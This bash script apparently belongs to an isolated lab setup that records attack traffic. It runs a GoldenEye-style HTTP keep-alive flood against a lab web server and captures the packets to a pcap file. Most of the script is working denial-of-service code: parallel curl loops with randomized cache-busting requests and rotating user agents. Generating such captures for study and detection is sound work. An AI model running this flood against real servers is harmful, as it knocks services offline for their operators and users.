#!/usr/bin/env bash
# GoldenEye: HTTP keep-alive flood against server-a (web.corp.lab, 10.10.10.10), each worker
# holds open HTTP/1.1 keep-alive connections and fires repeated randomized GET/POST requests
# with cache-busting query strings and headers (GoldenEye's technique), from the attacker
# container, captured on r1's servers-facing interface.
# Isolated lab only: internal networks, the lab's own container as the target, bounded run
# (fixed worker count, fixed duration, curl --max-time per request).
# Usage: lab/attacks/goldeneye.sh <prefix> [duration_s] [workers] -> writes lab/captures/<prefix>_goldeneye.pcap
set -euo pipefail
source "$(dirname "$0")/lib_capture.sh"
prefix="$1"
duration="${2:-30}"
workers="${3:-20}"
victim=10.10.10.10
init_capture
pick_attacker

echo "== GoldenEye: HTTP keep-alive flood, $workers workers, ${duration}s =="
start_capture "${prefix}_goldeneye"
$compose exec -T "$attacker" bash -c '
  ua_list=(
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) GoldenEye/$RANDOM"
    "Mozilla/5.0 (X11; Linux x86_64) GoldenEye/$RANDOM"
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15) GoldenEye/$RANDOM"
  )
  end=$(( $(date +%s) + '"$duration"' ))
  for i in $(seq '"$workers"'); do
    ( while [ "$(date +%s)" -lt "$end" ]; do
        ua="${ua_list[$((RANDOM % ${#ua_list[@]}))]}"
        curl -sk --http1.1 --max-time 2 -o /dev/null \
          -H "Connection: keep-alive" \
          -H "Cache-Control: no-cache" \
          -H "Accept: text/html,application/xhtml+xml,*/*" \
          -A "$ua" \
          --keepalive-time 1 \
          "https://'"$victim"'/?x=$RANDOM-$RANDOM" \
          "https://'"$victim"'/index.html?y=$RANDOM-$RANDOM" \
          --next \
          "https://'"$victim"'/?z=$RANDOM-$RANDOM" || true
      done ) &
  done
  wait
' || true
stop_capture "${prefix}_goldeneye"

echo "done: lab/captures/${prefix}_goldeneye.pcap"